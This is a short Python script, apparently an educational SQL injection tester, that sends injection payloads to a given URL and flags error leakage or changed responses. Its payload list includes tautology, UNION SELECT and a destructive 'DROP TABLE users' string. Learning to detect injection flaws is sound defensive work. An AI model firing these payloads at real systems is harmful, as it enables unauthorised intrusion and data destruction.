import requests
import sys

PAYLOADS = [
    "1",                    
    "1' OR '1'='1",               
    "1' -- ",                    
    "1' UNION SELECT 1, 'a', 2 --",
    "'; DROP TABLE users; --",    
]

def test_url(base_url):
    print("Testing", base_url)
    normal_resp = requests.get(base_url, params={"id": PAYLOADS[0]})
    normal_text = normal_resp.text
    print(f"Normal response status: {normal_resp.status_code}, len={len(normal_text)}")

    vulnerable = False
    for payload in PAYLOADS[1:]:
        try:
            r = requests.get(base_url, params={"id": payload}, timeout=10)
        except Exception as e:
            print(f"Payload {payload!r} produced request error: {e}")
            continue
        text = r.text
        status = r.status_code

        print(f"Payload: {payload!r} -> status {status}, len={len(text)}")

        sql_error_signs = ["sqlite3", "syntax error", "SQL", "database error", "sqlite"]
        if any(sign.lower() in text.lower() for sign in sql_error_signs):
            print("  -> Possible SQL error leakage detected (error text found).")
            vulnerable = True

      
        if abs(len(text) - len(normal_text)) > 50:
            print("  -> Response changed significantly compared to a normal request.")
            vulnerable = True

    if vulnerable:
        print("\nResult: THIS APPLICATION IS LIKELY VULNERABLE (based on naive checks).")
    else:
        print("\nResult: No obvious signs detected by these basic heuristics.")
    print("Reminder: These checks are shallow heuristics for learning only.")

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: python sqli_tester.py http://localhost:5000/user")
        sys.exit(1)
    test_url(sys.argv[1])
